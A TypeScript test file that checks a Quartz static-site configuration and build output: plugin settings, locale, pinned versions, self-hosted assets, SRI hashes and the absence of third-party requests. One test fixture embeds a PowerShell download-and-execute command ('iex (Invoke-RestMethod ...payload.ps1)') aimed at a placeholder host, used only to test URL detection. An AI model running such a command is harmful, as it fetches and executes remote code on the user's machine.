import { describe, test, before } from "node:test"
import assert from "node:assert/strict"
import path from "node:path"
import fs from "node:fs/promises"
import { parse as parseYaml } from "yaml"
import {
  buildSite,
  listArtifacts,
  externalResourceUrls,
  readTextArtifacts,
  repoRoot,
  siteBaseUrl,
  thirdPartyRequests,
  tmpDir,
} from "./helpers/build.ts"

const contentDir = path.join(repoRoot, "content")
const outDir = path.join(tmpDir, "skeleton")

describe("站点骨架：配置契约", () => {
  test("quartz.config.yaml 与规格里的配置表逐条一致", async () => {
    const raw = await fs.readFile(path.join(repoRoot, "quartz.config.yaml"), "utf8")
    const config = parseYaml(raw)
    const c = config.configuration

    assert.equal(c.baseUrl, "notes.vasantlong.de5.net")
    assert.equal(c.locale, "zh-CN")
    assert.equal(c.analytics, null)
    assert.equal(c.enableSPA, true)
    assert.equal(c.enablePopovers, true)
    const explorer = config.plugins.find(
      (p: { source: string }) => p.source === "@quartz-community/explorer",
    )
    assert.ok(explorer, "探索树插件必须在配置里")
    assert.equal(explorer.options?.folderClickBehavior, "link")
    assert.equal(c.publishAssets, "referenced")
    assert.equal(c.links.markdownLinkResolution, "shortest")
    assert.equal(c.links.disableBrokenWikilinks, true)
    assert.equal(c.contentIndex.enableSiteMap, true)
    assert.equal(c.contentIndex.enableRSS, false)
    assert.equal(c.drafts.publish, false)
    assert.equal(c.theme.fontOrigin, "local")
    assert.equal(c.theme.cdnCaching, false)
    assert.ok(c.pageTitle, "pageTitle 必须非空")
    for (const pattern of ["private", "templates", ".obsidian", "inbox"]) {
      assert.ok(c.ignorePatterns.includes(pattern), `ignorePatterns 缺 ${pattern}`)
    }
  })

  test("字体不再走 Google Fonts", async () => {
    const raw = await fs.readFile(path.join(repoRoot, "quartz.config.yaml"), "utf8")
    const config = parseYaml(raw)
    const fonts = config.plugins.find(
      (p: { source: string }) => p.source === "@quartz-community/quartz-fonts",
    )
    assert.ok(fonts, "字体插件必须在配置里")
    assert.equal(fonts.enabled, true)
    // 插件默认就是 googleFonts：写成「不等于 googleFonts」在选项缺失时会假通过。
    assert.equal(fonts.options?.fontOrigin, "local")
  })

  test("插件矩阵与规格一致", async () => {
    const raw = await fs.readFile(path.join(repoRoot, "quartz.config.yaml"), "utf8")
    const config = parseYaml(raw)
    const state = new Map<string, boolean>(
      config.plugins.map((p: { source: string; enabled?: boolean }) => [
        p.source,
        p.enabled !== false,
      ]),
    )
    const mustBeOn = [
      "explicit-publish",
      "bases-page",
      "canvas-page",
      "note-properties",
      "alias-redirects",
      "backlinks",
      "graph",
      "explorer",
      "search",
      "table-of-contents",
      "latex",
      "obsidian-flavored-markdown",
      "github-flavored-markdown",
      "syntax-highlighting",
      "breadcrumbs",
      "darkmode",
      "reader-mode",
      "article-title",
      "page-title",
      "description",
      "content-meta",
      "created-modified-date",
      "favicon",
      "cname",
      "spacer",
      "unlisted-pages",
      "tag-list",
    ]
    const mustBeOff = [
      "encrypted-pages",
      "og-image",
      "comments",
      "citations",
      "roam",
      "ox-hugo",
      "recent-notes",
      "stacked-pages",
    ]
    for (const name of mustBeOn) {
      assert.equal(state.get("@quartz-community/" + name), true, `${name} 应开启`)
    }
    for (const name of mustBeOff) {
      assert.equal(state.get("@quartz-community/" + name), false, `${name} 应显式关闭`)
    }
    // 页脚改由本地 quartz/components/SiteFooter.tsx 在 frame 里渲染（标准两行 + 双语），
    // 插件的 “Created with Quartz” 硬编码拼不出来，故整条从配置里摘掉。
    assert.equal(
      state.get("@quartz-community/footer"),
      undefined,
      "footer 插件应已移除（页脚由 SiteFooter.tsx 渲染）",
    )
  })

  test("插件版本被锁死：精确版本 + 锁文件条目", async () => {
    const pkg = JSON.parse(await fs.readFile(path.join(repoRoot, "package.json"), "utf8"))
    const lock = JSON.parse(await fs.readFile(path.join(repoRoot, "package-lock.json"), "utf8"))
    const pluginDeps = Object.entries(pkg.dependencies).filter(([name]) =>
      name.startsWith("@quartz-community/"),
    )
    assert.ok(pluginDeps.length > 0)
    for (const [name, range] of pluginDeps) {
      assert.match(String(range), /^\d+\.\d+\.\d+$/, `${name} 必须精确锁定，不能是 ${range}`)
      const locked = lock.packages[`node_modules/${name}`]
      assert.ok(locked, `锁文件缺 ${name}`)
      assert.equal(locked.version, range, `${name} 锁文件版本与 package.json 不一致`)
      assert.ok(locked.resolved && locked.integrity, `${name} 缺 resolved/integrity`)
    }
  })
})

describe("站点骨架：构建产物", () => {
  let artifacts: Map<string, string>
  let files: string[]

  before(async () => {
    await buildSite({ contentDir, outDir })
    artifacts = await readTextArtifacts(outDir)
    files = await listArtifacts(outDir)
  })

  test("条目构建出 HTML，页面标题取自 frontmatter", async () => {
    const entrySource = await fs.readFile(path.join(contentDir, "这座花园是什么.md"), "utf8")
    const title = /^title:\s*(.+)$/m.exec(entrySource)?.[1]?.trim()
    assert.ok(title, "真实条目必须带 title")
    const html = [...artifacts.entries()].find(
      ([name]) => name.endsWith(".html") && name.includes("这座花园是什么"),
    )
    assert.ok(html, "条目没有对应 HTML：" + [...artifacts.keys()].join(", "))
    assert.ok(html[1].includes(`<title>${title}</title>`), "页面标题应来自 frontmatter")
  })

  test("探索树目录标题可导航（folderClickBehavior=link）", async () => {
    const html = artifacts.get("这座花园是什么.html")
    assert.ok(html, "缺条目 HTML")
    assert.match(html!, /class="[^"]*explorer[^"]*"[^>]*data-behavior="link"/)
  })

  test("locale zh-CN 落到 html lang 与界面文案", async () => {
    const html = artifacts.get("这座花园是什么.html")
    assert.ok(html, "缺条目 HTML")
    // Quartz 把 locale 的语种部分写进 lang（zh-CN → zh）
    assert.match(html!, /<html[^>]*lang="zh"/)
    assert.ok(html!.includes(`placeholder="搜索内容..."`), "界面文案应该是中文")
  })

  test("产物里不存在任何第三方域名请求", async () => {
    assert.deepEqual(
      thirdPartyRequests(artifacts, await siteBaseUrl()),
      [],
      "产物仍在请求第三方资源",
    )
  })

  test("代码块里的 URL 不算第三方请求，真实 img 仍会被抓到", () => {
    const html =
      `<pre><code>iex (Invoke-RestMethod -Uri 'https://third-party.example/payload.ps1')</code></pre>` +
      `<p><img src="https://cdn.third-party.example/x.png"></p>`
    assert.deepEqual(externalResourceUrls(html, { kind: "html" }), [
      "https://cdn.third-party.example/x.png",
    ])
  })

  test("第三方库改为自托管，且本地文件齐全", async () => {
    const required = [
      "static/vendor/d3.min.js",
      "static/vendor/pixi.min.js",
      "static/vendor/katex/katex.min.css",
      // mermaid 运行时与它的载入器薄壳（图渲染脚本 import 的就是这个载入器，别再指回 cdnjs）
      "static/mermaid-loader.js",
      "static/vendor/mermaid/mermaid.min.js",
    ]
    for (const rel of required) {
      assert.ok(files.includes(rel), `缺自托管资源 ${rel}`)
    }
    const katexCss = await fs.readFile(
      path.join(outDir, "static/vendor/katex/katex.min.css"),
      "utf8",
    )
    const localRefs = [...katexCss.matchAll(/url\(\s*['"]?([^'")]+)['"]?\s*\)/g)].map((m) => m[1])
    assert.ok(localRefs.length > 0, "KaTeX CSS 应该引用字体文件")
    for (const ref of localRefs) {
      assert.ok(!/^(https?:)?\/\//.test(ref), `KaTeX CSS 仍引用远程字体 ${ref}`)
      const resolved = path.posix.normalize(path.posix.join("static/vendor/katex", ref))
      assert.ok(files.includes(resolved), `KaTeX CSS 引用的字体不存在：${resolved}`)
    }
  })

  test("HTML 导出型归档：入口页与静态快照都在产物里", async () => {
    assert.ok(
      files.includes("static/archive/staruml-doc/html-docs/index.html"),
      "缺 StarUML-doc 静态归档入口",
    )
    const entry = artifacts.get("archive/staruml-doc/index.html")
    assert.ok(entry, "缺 StarUML-doc 归档入口页")
    assert.ok(
      entry!.includes(
        "https://notes.vasantlong.de5.net/static/archive/staruml-doc/html-docs/index.html",
      ),
      "归档入口页应链接到静态快照",
    )
    assert.match(
      entry!,
      /<a\b[^>]*href="https:\/\/notes\.vasantlong\.de5\.net\/static\/archive\/staruml-doc\/html-docs\/index\.html"[^>]*data-router-ignore/,
      "静态归档链接必须绕过 SPA 路由（data-router-ignore），否则 frameset 相对路径会按旧页面解析成 404",
    )
    const spaScripts = [...artifacts].filter(
      ([name, text]) => name.endsWith(".js") && text.includes("routerIgnore"),
    )
    assert.ok(spaScripts.length > 0, "产物里应包含 SPA 路由脚本")
    assert.ok(
      spaScripts.some(([, text]) => text.includes('startsWith("/static/")')),
      "SPA 路由必须跳过 /static/ 下的静态文件",
    )
    const snapshot = artifacts.get("static/archive/staruml-doc/html-docs/index.html")
    assert.ok(snapshot, "缺静态归档原文")
    assert.ok(!snapshot!.includes("fonts.googleapis.com"), "静态归档不应再引用 Google Fonts")
  })

  test("自托管脚本的完整性哈希与本地副本一致，不沿用 CDN 哈希", async () => {
    const { createHash } = await import("node:crypto")
    const pairs: { artifact: string; file: string; hash: string }[] = []
    const jsPair =
      /(["'`])(\/static\/vendor\/[^"'`]+)\1\s*,\s*(["'`])(sha(?:256|384|512)-[A-Za-z0-9+/=]+)\3/g
    const htmlPair =
      /\bsrc=(["'])(\/static\/vendor\/[^"']+)\1[^>]*?\bintegrity=(["'])(sha(?:256|384|512)-[A-Za-z0-9+/=]+)\3/gi

    for (const [artifact, text] of artifacts) {
      for (const pattern of [jsPair, htmlPair]) {
        pattern.lastIndex = 0
        let match: RegExpExecArray | null
        while ((match = pattern.exec(text)) !== null) {
          pairs.push({ artifact, file: match[2], hash: match[4] })
        }
      }
    }
    assert.ok(pairs.length > 0, "产物里应至少有一处自托管脚本的 SRI 哈希")

    for (const pair of pairs) {
      const rel = pair.file.replace(/^\//, "")
      assert.ok(files.includes(rel), `${pair.artifact} 指向不存在的自托管文件 ${pair.file}`)
      const algorithm = /^(sha256|sha384|sha512)-/.exec(pair.hash)?.[1]
      assert.ok(algorithm, `无法识别的 SRI 哈希：${pair.hash}`)
      const body = await fs.readFile(path.join(outDir, rel))
      const expected = `${algorithm}-${createHash(algorithm).update(body).digest("base64")}`
      assert.equal(
        pair.hash,
        expected,
        `${pair.artifact} 给 ${pair.file} 写的 SRI 哈希与本地文件不符`,
      )
    }
  })
})
